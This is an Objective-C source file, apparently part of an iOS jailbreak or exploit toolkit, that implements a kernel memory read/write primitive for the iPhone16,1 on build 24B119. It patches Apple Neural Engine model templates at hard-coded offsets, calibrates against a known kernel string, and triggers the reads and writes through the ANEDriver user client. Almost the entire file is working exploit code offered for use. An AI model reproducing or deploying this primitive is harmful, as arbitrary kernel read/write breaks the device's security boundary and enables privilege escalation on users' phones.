// F2 carrier implementation - lara-f2's ANE-compute read/write design, ported to
// Terminus's transport.  GPL-3.0, Terminus/lara-f2 credits preserved.
//
// The signed lara-f2 profile for iPhone16,1 / 24B119 (kernel UUID 29139CC0) supplies
// the ane_template data: the patch offsets into the h16 21-op/23-op templates, the
// read deltas, and the slot map.  The read constant C (0x39400) is a property of the
// h16 21-op template (the base constructor zeroes resource+0x200), stable across
// loads.
#import "f2_carrier.h"
#import <mach/mach.h>

// IOKit declarations (the IOKit headers are private on iOS; the functions live in
// the IOKit framework which is linked via the project's other IOKit usage).
typedef mach_port_t io_service_t;
typedef mach_port_t io_object_t;
typedef mach_port_t io_connect_t;
typedef mach_port_t io_iterator_t;
extern kern_return_t IOServiceOpen(io_service_t service, task_t owningTask,
    uint32_t type, io_connect_t *connect);
extern kern_return_t IOObjectRelease(io_object_t object);
extern kern_return_t IOConnectCallStructMethod(mach_port_t connection,
    uint32_t selector, const void *input, size_t inputCnt,
    void *output, size_t *outputCnt);
extern const mach_port_t kIOMainPortDefault;
#undef IOServiceMatching
extern io_iterator_t IOServiceGetMatchingService(mach_port_t mainPort,
    void *matching);
extern void *IOServiceMatching(const char *name);

// ---- lara-f2 signed profile: iPhone16,1 / 24B119 / 29139CC0 ----
// ane_template.read / .patch_offsets.read
static const uint32_t kF2ReadVSub        = 112;
static const uint32_t kF2ReadDelta20     = 8;
static const uint32_t kF2ReadDelta28     = 0xffffe178; // 4294959432
static const uint32_t kF2PoReadV64Lo     = 16828;
static const uint32_t kF2PoReadV64Hi     = 17136;
static const uint32_t kF2PoReadDelta20   = 17472;
static const uint32_t kF2PoReadDelta28   = 17780;
static const uint32_t kF2PoReadPX21Lo    = 16772;
static const uint32_t kF2PoReadPX21Hi    = 17080;
static const uint32_t kF2PoReadPX20Add   = 17388;
static const uint32_t kF2PoReadPX28Add   = 17696;
// ane_template.slots
static const uint32_t kF2SlotX21Lo       = 367;
static const uint32_t kF2SlotX21Hi       = 368;
static const uint32_t kF2SlotX20Lo       = 369;
static const uint32_t kF2SlotX20Hi       = 370;
static const uint32_t kF2SlotX20Add      = 373;
static const uint32_t kF2SlotX28Add      = 301;
// ane_template.write / .patch_offsets.write
static const uint32_t kF2WriteDelta20    = 0;
static const uint32_t kF2WriteDelta28    = 24;
static const uint32_t kF2PoWritePX20Lo   = 16772;
static const uint32_t kF2PoWritePX20Hi   = 17080;
static const uint32_t kF2PoWritePX21Lo   = 17388;
static const uint32_t kF2PoWritePX21Hi   = 17696;
static const uint32_t kF2PoWritePX28Add  = 18004;
static const uint32_t kF2PoWritePX20Add  = 18312;
static const uint32_t kF2PoWriteX20LoValue  = 16828;
static const uint32_t kF2PoWriteX20LoZero  = 16856;
static const uint32_t kF2PoWriteX20HiValue  = 17136;
static const uint32_t kF2PoWriteX20HiZero  = 17164;
static const uint32_t kF2PoWriteX21LoValue  = 17444;
static const uint32_t kF2PoWriteX21LoZero  = 17472;
static const uint32_t kF2PoWriteX21HiValue  = 17752;
static const uint32_t kF2PoWriteX21HiZero  = 17780;
static const uint32_t kF2PoWriteX28AddValue = 18088;
static const uint32_t kF2PoWriteX28AddZero = 18060;
static const uint32_t kF2PoWriteX20AddZero = 18368;
static const uint32_t kF2PoWriteX20AddZero2= 18396;
// ane_template.read
static const uint32_t kF2OutOffset       = 128;   // out+0x80 = the result
static const uint32_t kF2FinalOffset     = 8032;  // the C constant's location
// The read constant C for the h16 21-op template (lara-f2 EXPLOITATION.md §5).
// The runtime calibration verifies it against a kernel string with known content
// and replaces it when the device's template build differs.
static const uint64_t kF2ReadConstantC   = 0x39400;
static const uint64_t kF2CalibrationVA   = 0xfffffff00745b561ULL; // "com.apple.private.ane.bonded.allow"
static const uint64_t kF2CalibrationWord = 0x6c7070612e6d6f63ULL; // "com.appl" LE
static uint64_t gF2CalibratedC = 0;
static BOOL gF2Calibrated = NO;

static NSMutableData *gF2ReadTemplate;   // 21-op f2leak_tpl_h16
static NSMutableData *gF2WriteTemplate;  // 23-op leak23_h16
static io_connect_t gF2Connection = MACH_PORT_NULL;

@implementation KRWF2Carrier

- (NSURL *)templateURL:(NSString *)name {
    NSString *path = [NSBundle.mainBundle pathForResource:name ofType:nil];
    if (!path) path = [[NSBundle bundleForClass:self.class]
        pathForResource:name ofType:nil];
    return path ? [NSURL fileURLWithPath:path] : nil;
}

- (BOOL)prepareWithError:(NSError ** _Nullable)error {
    if (gF2ReadTemplate && gF2WriteTemplate) return YES;
    NSData *r = [NSData dataWithContentsOfURL:
        [self templateURL:@"f2leak_tpl_h16.hwx"]];
    NSData *w = [NSData dataWithContentsOfURL:
        [self templateURL:@"leak23_h16.hwx"]];
    if (!r || r.length < 0x4800 || !w || w.length < 0x4800) {
        if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier" code:1
            userInfo:@{NSLocalizedDescriptionKey:
                @"F2 templates are missing from the app bundle"}];
        return NO;
    }
    gF2ReadTemplate = [r mutableCopy];
    gF2WriteTemplate = [w mutableCopy];
    // The raw ANEDriver user client for the sel0 struct call.  The program
    // handles are device-global, so a fresh connection works with handles
    // loaded through the app's ANEClient wrapper.
    if (gF2Connection == MACH_PORT_NULL) {
        io_service_t svc = IOServiceGetMatchingService(
            kIOMainPortDefault, IOServiceMatching("ANEDriver"));
        if (svc) {
            kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1,
                                             &gF2Connection);
            IOObjectRelease(svc);
            if (kr != KERN_SUCCESS) gF2Connection = MACH_PORT_NULL;
        }
    }
    if (gF2Connection == MACH_PORT_NULL) {
        if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier" code:2
            userInfo:@{NSLocalizedDescriptionKey:
                @"ANEDriver user client could not be opened"}];
        return NO;
    }
    return YES;
}

- (uint64_t)sel0:(uint64_t)programHandle {
    uint8_t in[0x88];
    memset(in, 0, sizeof in);
    memcpy(in, &programHandle, sizeof programHandle);
    uint8_t out[0x88];
    memset(out, 0xcc, sizeof out);
    size_t outSize = sizeof out;
    kern_return_t kr = IOConnectCallStructMethod(gF2Connection, 0, in,
        sizeof in, out, &outSize);
    if (kr != KERN_SUCCESS) return 0;
    uint64_t out80 = 0;
    memcpy(&out80, out + kF2OutOffset, sizeof out80);
    return out80;
}

- (BOOL)read64AtAddress:(uint64_t)T
                  value:(uint64_t *)value
          programLoader:(uint64_t (^)(NSData *, NSString *,
                                                 NSError ** _Nullable))loader
                  error:(NSError ** _Nullable)error {
    if (!gF2ReadTemplate || !loader) return NO;
    /* One-time calibration BEFORE the caller's read: a known kernel string
     * is read through a fresh model and the device's actual C is derived
     * from its known content, so every caller read returns correct data. */
    if (!gF2Calibrated) {
        uint64_t Vc = kF2CalibrationVA - kF2ReadVSub;
        uint32_t cl = (uint32_t)Vc, ch = (uint32_t)(Vc >> 32);
        uint8_t *cb = (uint8_t *)gF2ReadTemplate.mutableBytes;
        memcpy(cb + kF2PoReadV64Lo, &cl, 4);
        memcpy(cb + kF2PoReadV64Hi, &ch, 4);
        memcpy(cb + kF2PoReadDelta20, &(uint32_t){kF2ReadDelta20}, 4);
        memcpy(cb + kF2PoReadDelta28, &(uint32_t){kF2ReadDelta28}, 4);
        uint64_t phc = loader(gF2ReadTemplate, @"f2cal", error);
        if (phc) {
            uint64_t outc = [self sel0:phc];
            if (outc) {
                gF2CalibratedC = outc - kF2CalibrationWord;
                gF2Calibrated = YES;
            }
        }
        if (!gF2Calibrated) {
            if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier"
                code:5 userInfo:@{NSLocalizedDescriptionKey:
                @"F2 calibration failed: the known-string read did not "
                @"return the expected content"}];
            return NO;
        }
    }
    uint64_t V = T - kF2ReadVSub;
    uint32_t vlo = (uint32_t)V, vhi = (uint32_t)(V >> 32);
    uint8_t *b = (uint8_t *)gF2ReadTemplate.mutableBytes;
    // The planar-map plane-id slots (per-build, from the signed profile).
    memcpy(b + kF2PoReadPX21Lo, &(uint32_t){kF2SlotX21Lo}, 4);
    memcpy(b + kF2PoReadPX21Hi, &(uint32_t){kF2SlotX21Hi}, 4);
    memcpy(b + kF2PoReadPX20Add, &(uint32_t){kF2SlotX20Add}, 4);
    memcpy(b + kF2PoReadPX28Add, &(uint32_t){kF2SlotX28Add}, 4);
    memcpy(b + kF2PoReadV64Lo, &vlo, 4);
    memcpy(b + kF2PoReadV64Hi, &vhi, 4);
    memcpy(b + kF2PoReadDelta20, &(uint32_t){kF2ReadDelta20}, 4);
    memcpy(b + kF2PoReadDelta28, &(uint32_t){kF2ReadDelta28}, 4);
    uint64_t ph = loader(gF2ReadTemplate, @"f2r", error);
    if (!ph) return NO;
    uint64_t out80 = [self sel0:ph];
    if (!out80) {
        if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier" code:3
            userInfo:@{NSLocalizedDescriptionKey:
                @"sel0 call failed for the read model"}];
        return NO;
    }
    if (value) *value = out80 - gF2CalibratedC;
    return YES;
}

- (BOOL)write64AtAddress:(uint64_t)T
                   value:(uint64_t)V
           programLoader:(uint64_t (^)(NSData *, NSString *,
                                                  NSError ** _Nullable))loader
                   error:(NSError ** _Nullable)error {
    if (!gF2WriteTemplate || !loader) return NO;
    uint8_t *b = (uint8_t *)gF2WriteTemplate.mutableBytes;
    uint32_t tlo = (uint32_t)T, thi = (uint32_t)(T >> 32);
    uint32_t vlo = (uint32_t)V, vhi = (uint32_t)(V >> 32);
    uint32_t z = 0;
    uint32_t p0 = kF2SlotX20Lo, p1 = kF2SlotX20Hi;
    uint32_t p2 = kF2SlotX21Lo, p3 = kF2SlotX21Hi;
    uint32_t p4 = kF2SlotX28Add, p5 = kF2SlotX20Add;
    uint32_t d18 = kF2WriteDelta28, d20 = kF2WriteDelta20;
    memcpy(b + kF2PoWritePX20Lo, &p0, 4);
    memcpy(b + kF2PoWriteX20LoValue, &tlo, 4);
    memcpy(b + kF2PoWriteX20LoZero, &z, 4);
    memcpy(b + kF2PoWritePX20Hi, &p1, 4);
    memcpy(b + kF2PoWriteX20HiValue, &thi, 4);
    memcpy(b + kF2PoWriteX20HiZero, &z, 4);
    memcpy(b + kF2PoWritePX21Lo, &p2, 4);
    memcpy(b + kF2PoWriteX21LoValue, &vlo, 4);
    memcpy(b + kF2PoWriteX21LoZero, &z, 4);
    memcpy(b + kF2PoWritePX21Hi, &p3, 4);
    memcpy(b + kF2PoWriteX21HiValue, &vhi, 4);
    memcpy(b + kF2PoWriteX21HiZero, &z, 4);
    memcpy(b + kF2PoWritePX28Add, &p4, 4);
    memcpy(b + kF2PoWriteX28AddZero, &z, 4);
    memcpy(b + kF2PoWriteX28AddValue, &d18, 4);
    memcpy(b + kF2PoWritePX20Add, &p5, 4);
    memcpy(b + kF2PoWriteX20AddZero, &d20, 4);
    memcpy(b + kF2PoWriteX20AddZero2, &d20, 4);
    uint64_t ph = loader(gF2WriteTemplate, @"f2w", error);
    if (!ph) return NO;
    /* The write executes during the model load (the 23-op program's DMA
     * performs the store) - lara-f2's kwrite64 unloads immediately after
     * the load with no sel0 call. */
    return YES;
}

@end
